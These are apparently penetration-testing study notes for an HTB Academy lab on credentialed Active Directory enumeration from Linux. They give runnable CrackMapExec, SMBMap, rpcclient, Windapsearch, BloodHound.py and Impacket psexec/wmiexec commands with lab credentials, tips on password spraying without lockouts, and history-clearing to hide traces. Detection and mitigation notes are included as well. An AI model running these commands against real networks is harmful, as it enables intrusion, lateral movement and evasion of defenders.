# Credentialed Enumeration — Linux Active Directory Reconnaissance
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ AD_HUB]]

> [!TLDR]
> **WHEN:** You have obtained valid domain credentials (cleartext, NTLM hash, or Kerberos ticket) and need to perform deep Active Directory enumeration from a Linux attack host.
>
> **FLOW:** AUTHENTICATE → ENUMERATE USERS/GROUPS → MAP SHARES/SESSIONS → VISUALIZE ATTACK PATHS (BloodHound) → PLAN LATERAL MOVEMENT
>
> **PRIMARY CHECKS:** `crackmapexec smb` → `rpcclient` → `bloodhound-python` → `windapsearch`
>
> **GOAL:** Map the entire AD environment, identify high-value targets, discover sensitive shares, track privileged user sessions, and visualize privilege escalation paths using native Linux tooling.

---

## 🎯 OBJECTIVE

Leverage valid domain credentials to perform comprehensive Active Directory enumeration from a Linux host. This phase transitions from the initial foothold to strategic attack planning by mapping users, groups, shares, sessions, and attack paths using a combination of multi-protocol frameworks (CrackMapExec), RPC utilities (rpcclient), LDAP enumerators (Windapsearch), and graph-based ingestors (BloodHound.py).

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Comprehensive BloodHound data collection (Requires valid creds)
sudo bloodhound-python -u 'forend' -p 'Klmcargo2' -ns 172.16.5.5 -d inlanefreight.local -c all

# Quick CME host and user sweep
sudo crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 --users --groups --shares
```

## Manual

### Tool Selection Strategy
- **CrackMapExec (CME):** Multi-protocol (SMB, LDAP, WinRM, MSSQL) enumeration and exploitation.
- **SMBMap:** Specialized SMB share enumeration and content exploration.
- **rpcclient:** MS-RPC interaction for object manipulation and RID/SID enumeration.
- **Impacket (psexec/wmiexec):** Remote command execution and semi-interactive shells.
- **Windapsearch:** LDAP-based enumeration for users, groups, and nested privileges.
- **BloodHound.py:** AD attack path visualization data collection.

> [!CHECK]  
> **Prerequisites:**
> - Valid domain user credentials (any permission level).
> - Cleartext password, NTLM hash, or SYSTEM access on a domain-joined host.
> - Network connectivity to Domain Controllers and target hosts (Ports 445, 389, 88, etc.).

---

# 🧭 02 — DECISION TREE

```text
                     VALID DOMAIN CREDENTIALS OBTAINED
                          │
                          ▼
                 What is the primary enumeration goal?
                    │
        ┌───────────┼───────────┬───────────────┬───────────────┐
        ▼           ▼           ▼               ▼               ▼
   Map Attack    Enumerate   Find Sensitive   Track Privileged  Visualize
   Paths         Objects     Data             Sessions          Trusts
        │           │           │               │               │
        ▼           ▼           ▼               ▼               ▼
   BloodHound    rpcclient   CME/SMBMap      CME             BloodHound
   .py           /Windap     spider_plus     --loggedon      Trust Mapping
        │           │           │               │               │
        └─────┬─────┴─────┬─────┴───────┬───────┴───────┬───────┘
              ▼           ▼             ▼               ▼
         Analyze JSON  Identify RIDs   Hunt for        Identify
         in Neo4j GUI  / SIDs          Passwords       Lateral
                                         in Scripts    Movement Targets
              │           │             │               │
              └─────┬─────┴─────┬───────┴───────┬───────┘
                    ▼           ▼               ▼
              Plan Privilege Escalation & Lateral Movement
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — CrackMapExec (CME) Deep Enumeration

> [!WHEN]  
> You need a rapid, multi-protocol overview of the domain, including user status, group sizes, share permissions, and active sessions.

### EXPLOIT — User & Group Enumeration
```bash
# Enumerate all domain users (Note badpwdcount for password spraying safety)
sudo crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 --users

# Enumerate all domain groups and member counts
sudo crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 --groups
```
> [!CHECK]  
> **Key CME Output Indicators:**
> - **`badpwdcount`**: Failed password attempts. *Crucial for avoiding account lockouts during password spraying.*
> - **`baddpwdtime`**: Last failed authentication timestamp.
> - **`membercount`**: Helps identify large groups (e.g., `Contractors: 138`) vs. high-value small groups (e.g., `Domain Admins: 19`).

### EXPLOIT — Session & Share Hunting
```bash
# Check what users are currently logged into target hosts
sudo crackmapexec smb 172.16.5.130 -u forend -p Klmcargo2 --loggedon-users

# Enumerate available shares and permissions
sudo crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 --shares

# Crawl share contents using the spider_plus module
sudo crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 -M spider_plus --share 'Department Shares'

# View the generated JSON map
head -n 10 /tmp/cme_spider_plus/172.16.5.5.json 
```
> [!SUCCESS]  
> **Expected:** `(Pwn3d!)` indicator if the user is a local admin. Logged-on users reveal high-value targets (e.g., `lab_adm`, `svc_qualys`) currently active on file servers.

---

## Attack Vector 2 — SMBMap & Share Mapping

> [!WHEN]  
> You need detailed, recursive directory listings of specific SMB shares to locate sensitive configuration files or scripts.

### EXPLOIT
```bash
# Check share access and permissions
smbmap -u forend -p Klmcargo2 -d INLANEFREIGHT.LOCAL -H 172.16.5.5

# Recursive listing of directories in a specific share (directories only)
smbmap -u forend -p Klmcargo2 -d INLANEFREIGHT.LOCAL -H 172.16.5.5 -R 'Department Shares' --dir-only
```

---

## Attack Vector 3 — rpcclient & RID/SID Enumeration

> [!WHEN]  
> You need to interact directly with MS-RPC to enumerate objects by RID, bypass LDAP filtering, or test NULL session vulnerabilities.

### EXPLOIT
```bash
# 1. Establish authenticated connection
rpcclient -U "INLANEFREIGHT.LOCAL\forend%Klmcargo2" 172.16.5.5

# 2. List all domain users with RIDs
rpcclient $> enumdomusers
# Output: user:[administrator] rid:[0x1f4] ... user:[htb-student] rid:[0x457]

# 3. Query specific user by RID (Hex)
rpcclient $> queryuser 0x457
```

> [!CHECK]  
> **RID/SID Concepts:**
> - **RID (Relative Identifier):** The last part of a SID. 
> - **Common RIDs:** `0x1f4` (500) = Administrator, `0x200` (512) = Domain Admins, `0x201` (513) = Domain Users.
> - **Full SID Format:** `S-1-5-21-<domain-identifier>-<RID>`

---

## Attack Vector 4 — Windapsearch (LDAP Enumeration)

> [!WHEN]  
> You need to quickly identify privileged users, including those hidden in nested group memberships, using direct LDAP queries.

### EXPLOIT
```bash
# Enumerate Domain Admins group members
python3 windapsearch.py --dc-ip 172.16.5.5 -u forend@inlanefreight.local -p Klmcargo2 --da

# Find ALL privileged users via recursive group membership (Highly Effective)
python3 windapsearch.py --dc-ip 172.16.5.5 -u forend@inlanefreight.local -p Klmcargo2 -PU
```

---

## Attack Vector 5 — Impacket Execution & BloodHound Ingestion

> [!WHEN]  
> You need to establish remote shells or generate comprehensive attack path graphs.

### EXPLOIT — Impacket Shells
```bash
# Establish SYSTEM-level shell via service creation (SMB/445)
psexec.py inlanefreight.local/wley:'transporter@4'@172.16.5.125

# Semi-interactive shell via WMI
wmiexec.py inlanefreight.local/wley:'transporter@4'@172.16.5.5
```

### EXPLOIT — BloodHound Data Collection
```bash
# Collect all available AD data (Users, Groups, Computers, Domains, Trusts, ACLs)
sudo bloodhound-python -u 'forend' -p 'Klmcargo2' -ns 172.16.5.5 -d inlanefreight.local -c all

# Package JSON files for BloodHound GUI upload
zip -r ilfreight_bh.zip *.json
```

---

# 🧪 04 — VERIFICATION (HTB Academy Lab Context)

### Lab Question 1: "What AD User has a RID equal to Decimal 1170?"
```bash
# Step 1: Convert decimal 1170 to hex
python3 -c "print(hex(1170))"
# Output: 0x492

# Step 2: Use rpcclient to query the RID
rpcclient -U "INLANEFREIGHT.LOCAL\forend%Klmcargo2" 172.16.5.5
rpcclient $> queryuser 0x492
# OR
rpcclient $> enumdomusers | grep 0x492
```
> [!SUCCESS]  
> **Answer:** Extract the `Acct Name` from the `queryuser` output.

### Lab Question 2: "What is the membercount: of the 'Interns' group?"
```bash
# Method 1: Using CrackMapExec
sudo crackmapexec smb 172.16.5.5 -u forend -p Klmcargo2 --groups | grep -i interns

# Method 2: Using rpcclient
rpcclient -U "INLANEFREIGHT.LOCAL\forend%Klmcargo2" 172.16.5.5
rpcclient $> enumdomgroups | grep -i interns
# Note the RID, then:
rpcclient $> querygroup [RID_OF_INTERNS_GROUP]
```
> [!SUCCESS]  
> **Answer:** Extract the `Num Members` value from the output.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Enumeration generates massive amounts of LDAP and SMB logs. Clean up local artifacts to maintain operational security.

### Cleanup Procedures
```bash
# 1. Delete BloodHound JSON files and zip archives
rm -f *.json ilfreight_bh.zip

# 2. Delete CME spider_plus JSON outputs
rm -rf /tmp/cme_spider_plus/

# 3. Clear bash history to remove command-line credentials
history -c && history -w
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
LINUX CREDENTIALED ENUMERATION WORKFLOW
│
├── 1. INITIAL SWEEP
│    └── CME: --users (check badpwdcount), --groups, --shares
│
├── 2. DEEP DIVE
│    ├── SMBMap: Recursive share listings for sensitive files
│    ├── rpcclient: RID/SID enumeration and NULL session testing
│    └── Windapsearch: Nested privileged user discovery (-PU)
│
├── 3. SESSION HUNTING
│    └── CME: --loggedon-users (Find admins on file servers)
│
├── 4. VISUALIZATION
│    └── BloodHound.py: Collect all → Zip → Import to Neo4j GUI
│
└── 5. EXECUTION / LATERAL MOVEMENT
     └── Impacket: psexec.py / wmiexec.py to compromised hosts
```

---

# ⚡ 07 — QUICK REFERENCE

| Goal | Command / Syntax |
|---|---|
| **CME Enum Users** | `crackmapexec smb 172.16.5.25 -u forend -p Klmcargo2 --users` |
| **CME Enum Groups** | `crackmapexec smb 172.16.5.25 -u forend -p Klmcargo2 --groups` |
| **CME Logged On** | `crackmapexec smb 172.16.5.25 -u forend -p Klmcargo2 --loggedon-users` |
| **CME Spider Plus** | `crackmapexec smb 172.16.5.25 -u forend -p Klmcargo2 -M spider_plus --share '<Share>'` |
| **SMBMap Recursive** | `smbmap -u forend -p Klmcargo2 -d inlanefreight.local -H 172.16.5.25 -R '<Share>' --dir-only` |
| **rpcclient Connect** | `rpcclient -U "inlanefreight.local\forend%Klmcargo2" 172.16.5.25` |
| **rpcclient Enum Users** | `rpcclient $> enumdomusers` |
| **rpcclient Query RID** | `rpcclient $> queryuser <HEX_RID>` |
| **Decimal to Hex** | `python3 -c "print(hex(<DECIMAL>))"` |
| **Windapsearch Privs** | `python3 windapsearch.py --dc-ip 172.16.5.25 -u forend -p Klmcargo2 -PU` |
| **BloodHound Collect** | `sudo bloodhound-python -u 'forend' -p 'Klmcargo2' -ns 172.16.5.25 -d inlanefreight.local -c all` |
| **Impacket PSExec** | `psexec.py inlanefreight.local/forend:'Klmcargo2'@172.16.5.25` |
| **Impacket WMIExec** | `wmiexec.py inlanefreight.local/forend:'Klmcargo2'@172.16.5.25` |

---

# 🛡️ 08 — DEFENSIVE NOTES

| Attack Vector | Detection Signature (Event IDs) | Mitigation |
|---|---|---|
| **CME / SMBMap Enum** | High volume of Event ID 5140 (Share Access) and 5145 (Detailed File Share) from a single source IP. | Monitor for anomalous SMB enumeration patterns. Restrict standard users from enumerating all shares. |
| **BloodHound Collection** | Massive spike in Event ID 4662 (Directory Service Access) querying users, groups, computers, and ACLs. | Restrict LDAP read permissions for standard domain users. Monitor for bulk LDAP queries. |
| **rpcclient RID Bruteforce** | Event ID 4662 showing sequential RID queries or `enumdomusers` execution. | Implement RID cycling protection. Monitor for sequential LDAP/RPC queries. |
| **Windapsearch / LDAP** | Event ID 4662 with complex LDAP filters (e.g., recursive group membership queries). | Enable advanced LDAP logging. Alert on non-DC hosts performing deep AD queries. |
| **Impacket Execution** | Event ID 4697 (Service Installed) or Event ID 5140 (ADMIN$ access) followed by process creation. | Restrict ADMIN$ access to privileged users only. Monitor for `psexesvc` or `wmiprvse.exe` anomalies. |

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the credentials are valid."**
> 
> The vulnerability is **the default Active Directory configuration that allows *any* authenticated domain user to read the vast majority of AD objects, shares, and group memberships, providing attackers with a complete map of the environment to plan privilege escalation.**

> [!TLDR]  
> **1. Authenticate with CME → 2. Enumerate users/groups/shares → 3. Hunt logged-on admins → 4. Map nested privileges with Windapsearch → 5. Ingest BloodHound data → 6. Plan lateral movement.**

> [!WARNING]  
> **Always check `badpwdcount` before password spraying.** CME's `--users` output provides this critical metric. Spraying a password against an account that is already at 4/5 failed attempts (if the lockout threshold is 5) will immediately lock the account, alerting the blue team and ruining your operational security. Furthermore, BloodHound data collection is **extremely noisy**; perform it early in the engagement or during approved testing windows to avoid triggering SOC alerts.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ AD_HUB]]  ·  Manual home → [[README]]

